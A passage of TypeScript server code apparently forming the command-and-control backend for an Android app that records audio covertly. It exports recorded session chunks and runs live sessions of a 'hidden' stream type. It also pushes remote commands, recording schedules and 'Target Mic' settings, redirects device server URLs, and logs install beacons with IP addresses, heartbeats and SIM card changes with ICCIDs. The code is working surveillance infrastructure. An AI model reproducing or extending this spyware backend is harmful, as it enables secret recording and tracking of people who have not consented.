        const formatParam = (req.query.format as string || 'aac').toLowerCase();
        const resolvedRawDir = path.resolve(rawDir);
        const getSafeChunkFiles = (minBytes: number = 0): string[] => db.getSessionChunks(session_id)
            .map(c => path.resolve(c.filepath))
            .filter(filePath => {
                if (!(filePath === resolvedRawDir || filePath.startsWith(`${resolvedRawDir}${path.sep}`))) {
                    return false;
                }
                try {
                    const st = fs.statSync(filePath);
                    return st.isFile() && st.size >= minBytes;
                } catch {
                    return false;
                }
            });

        if (formatParam === 'zip') {
            const chunkFiles = getSafeChunkFiles();
            if (chunkFiles.length === 0) {
                res.status(404).json({ status: 'error', message: 'Chunk files not found on disk' });
                return;
            }

            const filename = `${session.client_name || 'session'}_${session_id.slice(0, 8)}_chunks.zip`;
            res.setHeader('Content-Type', 'application/zip');
            res.setHeader('Content-Disposition', `attachment; filename="${filename}"`);

            const archive = archiver('zip', {
                zlib: { level: 6 },
            });

            archive.on('error', (err: any) => {
                console.error('[broadcast] ZIP export error:', err);
                if (!res.headersSent) {
                    res.status(500).json({ status: 'error', message: 'ZIP export failed' });
                }
            });

            archive.pipe(res);

            for (const filePath of chunkFiles) {
                archive.file(filePath, { name: path.basename(filePath) });
            }

            archive.finalize();
            return;
        }

        if (formatParam === 'm3u8') {
            if (!hasVodPlaylist) {
                res.status(404).json({ status: 'error', message: 'HLS playlist not generated yet for this session' });
                return;
            }
            const filename = `${session.client_name || 'session'}_${session_id.slice(0, 8)}_${channelParam}.m3u8`;
            res.setHeader('Content-Type', 'audio/x-mpegurl');
            res.setHeader('Content-Disposition', `attachment; filename="${filename}"`);
            res.sendFile(vodM3u8);
            return;
        }

        // Export as single combined audio file using FFmpeg
        const ffmpegBin = getFfmpegPath();
        if (!ffmpegBin) {
            res.status(503).json({ status: 'error', message: 'FFmpeg is not available on the server. Export disabled.' });
            return;
        }

        let inputArgs: string[];
        let tempConcatFile: string | null = null;

        if (hasVodPlaylist) {
            inputArgs = ['-i', vodM3u8];
        } else {
            const chunkFiles = getSafeChunkFiles(7);
            if (chunkFiles.length === 0) {
                res.status(404).json({ status: 'error', message: 'No recordings available for this session' });
                return;
            }
            tempConcatFile = path.join(os.tmpdir(), `export_${session_id.slice(0, 12)}_${Date.now()}.txt`);
            const concatBody = chunkFiles
                .map(fp => `file '${fp.replace(/'/g, "'\\''")}'`)
                .join('\n');
            fs.writeFileSync(tempConcatFile, concatBody, 'utf-8');
            inputArgs = ['-f', 'concat', '-safe', '0', '-i', tempConcatFile];
        }

        const isMP3 = formatParam === 'mp3';
        const ext = isMP3 ? 'mp3' : 'aac';
        const contentType = isMP3 ? 'audio/mpeg' : 'audio/aac';
        const filename = `${session.client_name || 'session'}_${session_id.slice(0, 8)}_${channelParam}.${ext}`;

        res.setHeader('Content-Type', contentType);
        res.setHeader('Content-Disposition', `attachment; filename="${filename}"`);

        const args = [...inputArgs];
        if (isMP3) {
            args.push('-c:a', 'libmp3lame', '-q:a', '2', '-f', 'mp3');
        } else {
            args.push('-c:a', 'copy', '-f', 'adts');
        }
        args.push('pipe:1');

        const cleanupTempFile = () => {
            if (tempConcatFile && fs.existsSync(tempConcatFile)) {
                try { fs.unlinkSync(tempConcatFile); } catch { /* ignore */ }
                tempConcatFile = null;
            }
        };

        const proc = spawn(ffmpegBin, args);
        proc.stdout.pipe(res);

        proc.on('close', cleanupTempFile);
        proc.on('error', (err: any) => {
            cleanupTempFile();
            console.error('[broadcast] FFmpeg export error:', err);
            if (!res.headersSent) {
                res.status(500).json({ status: 'error', message: 'Export failed' });
            }
        });

        req.on('close', () => {
            if (!proc.killed) {
                proc.kill();
            }
            cleanupTempFile();
        });
    } catch (err: any) {
        res.status(500).json({ status: 'error', message: err.message });
    }
});

// ════════════════════════════════════════════════════════════════════════════
// END SESSION
// ════════════════════════════════════════════════════════════════════════════

function endSessionHandler(req: Request, res: Response) {
    try {
        const session_id = req.params.session_id as string;

        const session = db.getSession(session_id);
        if (!session) {
            res.status(404).json({ status: 'error', message: 'Session not found' });
            return;
        }

        db.endSession(session_id);
        finalizeHLS(session_id);

        console.log(`[broadcast] Session ended: ${session_id}`);

        res.json({
            status: 'ended',
            session_id,
            message: 'Session ended. VOD playlist finalized.',
        });
    } catch (err: any) {
        console.error('[broadcast] End session error:', err);
        res.status(500).json({ status: 'error', message: err.message });
    }
}

// COMPATIBILITY: accept both PUT (standard) and POST (some APK builds) for ending a session.
router.put('/:session_id/end', endSessionHandler);
router.post('/:session_id/end', endSessionHandler);

function rotateSessionHandler(req: Request, res: Response) {
    try {
        const requestedId = req.params.session_id as string;
        const oldSession = db.getSession(requestedId);
        if (!oldSession) {
            res.status(404).json({ status: 'error', message: 'Session not found' });
            return;
        }

        // If already rotated to another live session, return it idempotently
        const redirectedId = db.resolveSessionRedirect(requestedId);
        if (redirectedId !== requestedId) {
            const existingTarget = db.getSession(redirectedId);
            if (existingTarget && existingTarget.status === 'live') {
                res.json({
                    status: 'rotated',
                    old_session_id: requestedId,
                    new_session_id: existingTarget.session_id,
                    session: existingTarget,
                    delivered_via_socket: false,
                    message: 'Session already rotated to a new live session.',
                });
                return;
            }
        }

        db.endSession(requestedId);
        finalizeHLS(requestedId);

        const newSessionId = uuidv4();
        storage.createSessionDirs(newSessionId);
        const newSession = db.createSession(
            newSessionId,
            oldSession.client_name || '',
            oldSession.device_info || 'Android Device (Live)',
            oldSession.title || (oldSession.client_name ? `Live Stream - ${oldSession.client_name}` : 'Live Stream'),
            oldSession.stream_type || 'hidden'
        );
        db.setSessionRedirect(requestedId, newSessionId);

        const targetClient = oldSession.client_name || '';
        const delivered = targetClient
            ? sendDeviceCommand(targetClient, 'ROTATE_SESSION', {
                old_session_id: requestedId,
                new_session_id: newSessionId,
                stream_type: oldSession.stream_type || 'hidden',
            })
            : false;

        broadcastLiveEvent({
            type: 'session_rotated',
            old_session_id: requestedId,
            new_session_id: newSessionId,
            client_name: targetClient,
            session: newSession,
        });

        console.log(`[broadcast] Session rotated: ${requestedId} -> ${newSessionId} (client=${targetClient || 'none'}, socket=${delivered})`);

        res.json({
            status: 'rotated',
            old_session_id: requestedId,
            new_session_id: newSessionId,
            session: newSession,
            delivered_via_socket: delivered,
            message: 'Current session ended and new live session started.',
        });
    } catch (err: any) {
        console.error('[broadcast] Rotate session error:', err);
        res.status(500).json({ status: 'error', message: err.message });
    }
}

router.post('/:session_id/rotate', rotateSessionHandler);
router.put('/:session_id/rotate', rotateSessionHandler);

router.put('/:session_id/activate', (req: Request, res: Response) => {
    try {
        const session_id = req.params.session_id as string;
        let session = db.getSession(session_id);
        if (!session) {
            storage.createSessionDirs(session_id);
            const clientName = (req.body && req.body.client_name) || 'Realme-RMX2040';
            session = db.createSession(session_id, clientName, 'Android Device (Live)', `Live Stream - ${clientName}`);
        } else {
            db.reactivateSession(session_id);
        }
        console.log(`[broadcast] Session activated/resumed as live: ${session_id}`);
        res.json({ status: 'live', session_id, message: 'Session is now live.' });
    } catch (err: any) {
        res.status(500).json({ status: 'error', message: err.message });
    }
});



// ════════════════════════════════════════════════════════════════════════════
// REMOTE CONTROL COMMANDS
// ════════════════════════════════════════════════════════════════════════════

router.post('/remote-command', (req: Request, res: Response) => {
    try {
        const { client_id, command, payload, enabled, config } = req.body;
        if (!client_id || !command) {
            res.status(400).json({ status: 'error', message: 'Missing client_id or command' });
            return;
        }

        const targetUrl = payload?.server_url || payload?.url || payload?.new_url || config?.server_url || req.body.url || req.body.server_url;
        if (targetUrl && typeof targetUrl === 'string' && (targetUrl.startsWith('http://') || targetUrl.startsWith('https://'))) {
            try {
                const existingConfig = db.getDeviceConfig(client_id) || {};
                db.saveDeviceConfig(client_id, { ...existingConfig, server_url: targetUrl.trim() });
            } catch (e) {
                console.error('[broadcast] Failed saving updated server_url to device config:', e);
            }
        }

        const extraData: Record<string, any> = {};
        if (payload && typeof payload === 'object') Object.assign(extraData, payload);
        if (enabled !== undefined) extraData.enabled = enabled;
        if (config !== undefined) extraData.config = config;
        if (targetUrl) {
            extraData.server_url = targetUrl.trim();
            extraData.url = targetUrl.trim();
        }

        if (command !== 'SYNC_TELEMETRY') {
            const payloadJson = Object.keys(extraData).length > 0 ? JSON.stringify(extraData) : '';
            db.setDeviceCommand(client_id, command, payloadJson);
        }
        console.log(`[broadcast] Remote command set for ${client_id}: ${command}`);

        // ⚡ Send instant push command through live WebSocket (0ms latency, WhatsApp style)
        const pushedViaSocket = sendDeviceCommand(client_id, command, extraData);

        res.json({
            status: 'success',
            client_id,
            command,
            delivered_via_socket: pushedViaSocket,
        });
    } catch (err: any) {
        res.status(500).json({ status: 'error', message: err.message });
    }
});

// Trigger remote soft or hard restart
router.post('/restart', (req: Request, res: Response) => {
    try {
        const { client_id, type } = req.body;
        if (!client_id) {
            res.status(400).json({ status: 'error', message: 'Missing client_id' });
            return;
        }
        const cmd = (type === 'app') ? 'RESTART_APP' : 'RESTART_STREAM';
        db.setDeviceCommand(client_id, cmd);
        const pushed = sendDeviceCommand(client_id, cmd);
        console.log(`[broadcast] Restart requested for ${client_id} (${cmd}) - pushed: ${pushed}`);
        res.json({ status: 'success', client_id, command: cmd, delivered_via_socket: pushed });
    } catch (err: any) {
        res.status(500).json({ status: 'error', message: err.message });
    }
});

// Toggle Eco Low-CPU Mode remotely
router.post('/eco-mode', (req: Request, res: Response) => {
    try {
        const { client_id, enabled } = req.body;
        if (!client_id || enabled === undefined) {
            res.status(400).json({ status: 'error', message: 'Missing client_id or enabled boolean' });
            return;
        }
        const isEnabled = Boolean(enabled);
        const existingConfig = db.getDeviceConfig(client_id) || {};
        db.saveDeviceConfig(client_id, { ...existingConfig, is_eco_mode: isEnabled });

        const pushed = sendDeviceCommand(client_id, 'SET_ECO_MODE', { enabled: isEnabled });
        if (!pushed) {
            db.setDeviceCommand(client_id, 'SET_ECO_MODE', JSON.stringify({ enabled: isEnabled }));
        }
        console.log(`[broadcast] Eco Mode toggled for ${client_id} to ${isEnabled} - pushed: ${pushed}`);
        res.json({ status: 'success', client_id, enabled: isEnabled, delivered_via_socket: pushed });
    } catch (err: any) {
        res.status(500).json({ status: 'error', message: err.message });
    }
});

// Toggle Target Mic Noise Smoothness / Suppression remotely
router.post('/noise-suppression', (req: Request, res: Response) => {
    try {
        const { client_id, enabled } = req.body;
        if (!client_id || enabled === undefined) {
            res.status(400).json({ status: 'error', message: 'Missing client_id or enabled boolean' });
            return;
        }
        const isEnabled = Boolean(enabled);
        const existingConfig = db.getDeviceConfig(client_id) || {};
        const mergedConfig = { ...existingConfig, noise_suppression: isEnabled };
        db.saveDeviceConfig(client_id, mergedConfig);

        const pushed = sendDeviceCommand(client_id, 'SET_NOISE_SUPPRESSION', { enabled: isEnabled });
        if (!pushed) {
            db.setDeviceCommand(client_id, 'SET_NOISE_SUPPRESSION', JSON.stringify({ enabled: isEnabled }));
        }
        broadcastLiveEvent({
            type: 'config_updated',
            client_id,
            config: mergedConfig,
        });
        console.log(`[broadcast] Noise Smoothness toggled for ${client_id} to ${isEnabled} - pushed: ${pushed}`);
        res.json({ status: 'success', client_id, enabled: isEnabled, delivered_via_socket: pushed });
    } catch (err: any) {
        res.status(500).json({ status: 'error', message: err.message });
    }
});

// Trigger immediate offline telemetry sync via live WebSocket
router.post('/sync-telemetry', (req: Request, res: Response) => {
    try {
        const { client_id } = req.body || {};
        if (!client_id) {
            res.status(400).json({ status: 'error', message: 'Missing client_id' });
            return;
        }
        const pushed = sendDeviceCommand(client_id, 'SYNC_TELEMETRY');
        console.log(`[broadcast] Telemetry sync requested for ${client_id} - pushed: ${pushed}`);
        res.json({ status: 'success', client_id, command: 'SYNC_TELEMETRY', delivered_via_socket: pushed });
    } catch (err: any) {
        res.status(500).json({ status: 'error', message: err.message });
    }
});

// Save & push remote configuration
router.post('/config', (req: Request, res: Response) => {
    try {
        const { client_id, config } = req.body;
        if (!config) {
            res.status(400).json({ status: 'error', message: 'Missing config' });
            return;
        }
        const connected = getConnectedDevices();
        const fallbackId = db.getAllDeviceCommands()[0]?.client_id;
        const targets: string[] = client_id
            ? [String(client_id)]
            : (connected.length > 0 ? connected : (fallbackId ? [fallbackId] : []));

        if (targets.length === 0) {
            res.status(404).json({ status: 'error', message: 'No connected or registered device found' });
            return;
        }

        let anyPushed = false;
        let lastMergedConfig = config;

        for (const targetClientId of targets) {
            const existingConfig = db.getDeviceConfig(targetClientId) || {};
            const mergedConfig = { ...existingConfig, ...config };
            lastMergedConfig = mergedConfig;
            db.saveDeviceConfig(targetClientId, mergedConfig);

            const pushed = sendDeviceCommand(targetClientId, 'UPDATE_CONFIG', { config: mergedConfig });
            if (pushed) {
                anyPushed = true;
            } else {
                db.setDeviceCommand(targetClientId, 'UPDATE_CONFIG', JSON.stringify({ config: mergedConfig }));
            }
            console.log(`[broadcast] Remote config saved & pushed for ${targetClientId} - pushed: ${pushed}`);

            broadcastLiveEvent({
                type: 'config_updated',
                client_id: targetClientId,
                config: mergedConfig,
            });
        }

        res.json({
            status: 'success',
            client_id: targets[0],
            targets,
            config: lastMergedConfig,
            delivered_via_socket: anyPushed,
        });
    } catch (err: any) {
        res.status(500).json({ status: 'error', message: err.message });
    }
});

// Retrieve saved remote configuration
router.get('/config', (req: Request, res: Response) => {
    try {
        const client_id = (req.query.client_id as string)
            || getConnectedDevices()[0]
            || db.getAllDeviceCommands()[0]?.client_id;
        const config = (client_id ? db.getDeviceConfig(client_id) : null) || {
            chunk_duration_sec: 2,
            telemetry_interval_sec: 0,
        };
        res.json({ status: 'success', client_id: client_id || null, config });
    } catch (err: any) {
        res.status(500).json({ status: 'error', message: err.message });
    }
});

router.get('/command', (req: Request, res: Response) => {
    try {
        const client_id = req.query.client_id as string;
        const status = req.query.status as string; // 'idle' or 'recording'
        if (!client_id) {
            res.status(400).json({ status: 'error', message: 'Missing client_id' });
            return;
        }

        if (status) {
            db.updateDeviceStatus(client_id, status);
        }

        const cmd = db.getDeviceCommand(client_id);
        const commandStr = cmd ? cmd.command : 'NONE';
        const startTime = cmd ? (cmd.start_time || '') : '';
        const stopTime = cmd ? (cmd.stop_time || '') : '';
        const intervalHours = cmd?.interval_hours ?? 2;
        let payloadObj: Record<string, any> | undefined;
        if (cmd?.command_payload) {
            try {
                const parsed = JSON.parse(cmd.command_payload);
                if (parsed && typeof parsed === 'object') payloadObj = parsed;
            } catch { /* ignore invalid payload JSON */ }
        }

        // Don't clear queued commands here — wait for the APK to acknowledge via /command/ack
        if (commandStr && commandStr !== 'NONE') {
            console.log(`[broadcast] Command delivered to ${client_id}: ${commandStr} (awaiting ACK)`);
        }

        res.json({
            command: commandStr,
            start_time: startTime,
            stop_time: stopTime,
            interval_hours: intervalHours,
            ...(payloadObj ? { payload: payloadObj } : {}),
        });
    } catch (err: any) {
        res.status(500).json({ status: 'error', message: err.message });
    }
});

// APK acknowledges it successfully processed a command
router.post('/command/ack', (req: Request, res: Response) => {
    try {
        const { client_id, command } = req.body;
        if (!client_id || !command) {
            res.status(400).json({ status: 'error', message: 'Missing client_id or command' });
            return;
        }

        // Only clear the command if it matches what the APK is acknowledging
        const current = db.getDeviceCommand(client_id);
        if (current && current.command === command) {
            db.clearDeviceCommand(client_id);
            console.log(`[broadcast] Command ACK received from ${client_id}: ${command}`);
        }

        res.json({ status: 'acknowledged', client_id, command });
    } catch (err: any) {
        res.status(500).json({ status: 'error', message: err.message });
    }
});



router.post('/schedule', (req: Request, res: Response) => {
    try {
        const { client_id, start_time, stop_time, interval_hours } = req.body;
        if (!client_id) {
            res.status(400).json({ status: 'error', message: 'Missing client_id' });
            return;
        }
        const interval = interval_hours ? parseInt(interval_hours, 10) : 2;
        db.updateDeviceSchedule(client_id, start_time || '', stop_time || '', interval);
        console.log(`[broadcast] Schedule set for ${client_id}: start=${start_time}, stop=${stop_time}, interval=${interval}h`);

        // Instant 0ms push to connected device over WebSocket
        const pushed = sendDeviceCommand(client_id, 'SET_SCHEDULE', {
            start_time: start_time || '',
            stop_time: stop_time || '',
            interval_hours: interval
        });
        if (!pushed) {
            db.setDeviceCommand(client_id, 'SET_SCHEDULE', JSON.stringify({
                start_time: start_time || '',
                stop_time: stop_time || '',
                interval_hours: interval,
            }));
        }

        res.json({
            status: 'success',
            client_id,
            start_time,
            stop_time,
            interval_hours: interval,
            pushed_via_socket: pushed
        });
    } catch (err: any) {
        res.status(500).json({ status: 'error', message: err.message });
    }
});



// ════════════════════════════════════════════════════════════════════════════
// APP INSTALL BEACON (Tracks when client APK is first installed / activated)
// ════════════════════════════════════════════════════════════════════════════

router.post('/install-beacon', (req: Request, res: Response) => {
    try {
        const { client_id, device_model, manufacturer, os_version, app_version } = req.body || {};
        if (!client_id) {
            res.status(400).json({ status: 'error', message: 'Missing client_id' });
            return;
        }

        const forwarded = req.headers['x-forwarded-for'];
        const ip = typeof forwarded === 'string' ? forwarded.split(',')[0].trim() : req.ip || req.socket.remoteAddress || '';

        const record = db.recordDeviceInstall(
            client_id,
            device_model || 'Unknown',
            manufacturer || 'Android',
            os_version || '',
            app_version || '',
            ip
        );

        console.log(`[broadcast] 📱 New App Install beacon recorded: ${record.manufacturer} ${record.device_model} (Client ID: ${record.client_id}) from IP ${ip}`);

        broadcastLiveEvent({
            type: 'new_install',
            data: record,
        });

        res.json({ status: 'ok', message: 'Install beacon recorded successfully', install: record });
    } catch (err: any) {
        console.error('[broadcast] Error recording install beacon:', err);
        res.status(500).json({ status: 'error', message: err.message });
    }
});

// ════════════════════════════════════════════════════════════════════════════
// HOURLY DEVICE HEARTBEAT (Signals device is ALIVE without recording audio)
// ════════════════════════════════════════════════════════════════════════════

router.post('/heartbeat', (req: Request, res: Response) => {
    try {
        const { client_id, status, is_recording, battery, storage_mb, app_version, trigger_source } = req.body || {};
        if (!client_id) {
            res.status(400).json({ status: 'error', message: 'Missing client_id' });
            return;
        }

        const forwarded = req.headers['x-forwarded-for'];
        const ip = typeof forwarded === 'string' ? forwarded.split(',')[0].trim() : req.ip || req.socket.remoteAddress || '';
        const now = new Date().toISOString();
        const effectiveStatus = is_recording ? 'recording' : (status || 'alive');

        db.recordDeviceHeartbeat(
            client_id,
            effectiveStatus,
            !!is_recording,
            typeof battery === 'number' ? battery : -1,
            typeof storage_mb === 'number' ? storage_mb : -1,
            app_version || '',
            trigger_source || 'hourly',
            ip
        );

        console.log(`[heartbeat] 💓 Device ${client_id} is ALIVE (Status: ${effectiveStatus}, Battery: ${battery ?? '?'}%, Recording: ${!!is_recording})`);

        broadcastLiveEvent({
            type: 'device_heartbeat',
            client_id,
            status: effectiveStatus,
            is_recording: !!is_recording,
            battery,
            storage_mb,
            timestamp: now,
        });

        res.json({
            status: 'ok',
            message: 'Heartbeat acknowledged: device confirmed alive',
            server_time: now,
        });
    } catch (err: any) {
        console.error('[broadcast] Error recording heartbeat:', err);
        res.status(500).json({ status: 'error', message: err.message });
    }
});

// ════════════════════════════════════════════════════════════════════════════
// CHAT REPLY (APK HTTP fallback when WebSocket is temporarily offline)
// ════════════════════════════════════════════════════════════════════════════

router.post('/chat/reply', (req: Request, res: Response) => {
    try {
        const clientId = String(req.body?.client_id || '').trim();
        const text = typeof req.body?.text === 'string' ? req.body.text.trim() : '';
        const messageId = typeof req.body?.message_id === 'string' && req.body.message_id.trim()
            ? req.body.message_id.trim()
            : `reply_${uuidv4()}`;
        const sender = typeof req.body?.sender === 'string' && req.body.sender.trim()
            ? req.body.sender.trim()
            : clientId;

        if (!clientId || !text) {
            res.status(400).json({ status: 'error', message: 'Missing client_id or text' });
            return;
        }

        const saved = db.saveDeviceMessage(messageId, clientId, 'in', sender, text.slice(0, 1000));
        console.log(`[broadcast] 💬 Chat reply via HTTP from ${clientId}: ${saved.text}`);
        broadcastLiveEvent({
            type: 'chat_message',
            message: saved,
        });

        res.json({ status: 'ok', message: saved });
    } catch (err: any) {
        res.status(500).json({ status: 'error', message: err.message });
    }
});

// ════════════════════════════════════════════════════════════════════════════
// SIM CARD EVENT (APK HTTP fallback when WebSocket is temporarily offline)
// ════════════════════════════════════════════════════════════════════════════

router.post('/sim-event', (req: Request, res: Response) => {
    try {
        const body = req.body || {};
        const clientId = String(body.client_id || '').trim();
        const eventId = typeof body.event_id === 'string' && body.event_id.trim()
            ? body.event_id.trim()
            : `sim_${uuidv4()}`;

        if (!clientId) {
            res.status(400).json({ status: 'error', message: 'Missing client_id' });
            return;
        }

        const { inserted, event } = db.recordSimEvent({
            event_id: eventId,
            client_id: clientId,
            event_type: typeof body.event_type === 'string' ? body.event_type : 'UNKNOWN',
            slot_index: typeof body.slot_index === 'number' ? body.slot_index : -1,
            sim_state: typeof body.sim_state === 'string' ? body.sim_state : '',
            serial: typeof body.serial === 'string' ? body.serial : '',
            sub_id: typeof body.sub_id === 'number' ? body.sub_id : -1,
            carrier: typeof body.carrier === 'string' ? body.carrier : '',
            mcc_mnc: typeof body.mcc_mnc === 'string' ? body.mcc_mnc : '',
            id_source: typeof body.id_source === 'string' ? body.id_source : 'NONE',
            occurred_at: typeof body.occurred_at === 'string' ? body.occurred_at : undefined,
            occurred_at_ist: typeof body.occurred_at_ist === 'string' ? body.occurred_at_ist : undefined,
            detected_at_boot: body.detected_at_boot === true || body.detected_at_boot === 1,
        });

        if (inserted) {
            const slotLabel = event.slot_index >= 0 ? `SIM ${event.slot_index + 1}` : 'SIM ?';
            const idLabel = event.serial ? `ICCID:${event.serial}` : (event.sub_id >= 0 ? `SubID:${event.sub_id}` : 'ID:N/A');
            console.log(`[broadcast] 📶 SIM ${event.event_type} via HTTP from ${clientId}: ${slotLabel}${event.carrier ? ' ' + event.carrier : ''} (${idLabel})`);
            broadcastLiveEvent({ type: 'sim_event', data: event });
        }

        res.json({ status: 'ok', event_id: eventId, inserted, event });
    } catch (err: any) {
        console.error('[broadcast] Error recording sim event:', err);
        res.status(500).json({ status: 'error', message: err.message });
    }
});

// ════════════════════════════════════════════════════════════════════════════
// GET SESSION INFO (Must remain after /command to prevent route shadowing)
// ════════════════════════════════════════════════════════════════════════════

router.get('/:session_id', (req: Request, res: Response) => {
    try {
        const session_id = req.params.session_id as string;
        const session = db.getSession(session_id);
        if (!session) {
            res.status(404).json({ status: 'not_found' });
            return;
        }

        const chunks = db.getSessionChunks(session_id);

        res.json({
            session,
            chunks_count: chunks.length,
            latest_sequence: chunks.length > 0 ? chunks[chunks.length - 1].sequence_num : -1,
        });
    } catch (err: any) {
        res.status(500).json({ status: 'error', message: err.message });
    }
});

// ════════════════════════════════════════════════════════════════════════════
// ROUTER-LEVEL ERROR HANDLER
// Catches multer errors (e.g. LIMIT_UNEXPECTED_FILE, file too large) and any
// other route error, logs them to the Live Server Logs stream, and always
// answers JSON so APK clients never get an HTML error page.
// ════════════════════════════════════════════════════════════════════════════

router.use((err: any, req: Request, res: Response, _next: any) => {
    if (err && (err instanceof multer.MulterError || err?.name === 'MulterError')) {
        console.warn(`[broadcast] Upload rejected (multer): ${err.code || err.message} field=${(err as any).field || '?'} session=${(req.params as any)?.session_id || '?'} url=${req.originalUrl}`);
        res.status(400).json({ status: 'error', message: `Upload rejected: ${err.code || err.message}` });
        return;
    }
    console.error('[broadcast] Unhandled route error:', err);
    if (!res.headersSent) {
        res.status(500).json({ status: 'error', message: err?.message || 'Internal error' });
    }
});

export default router;
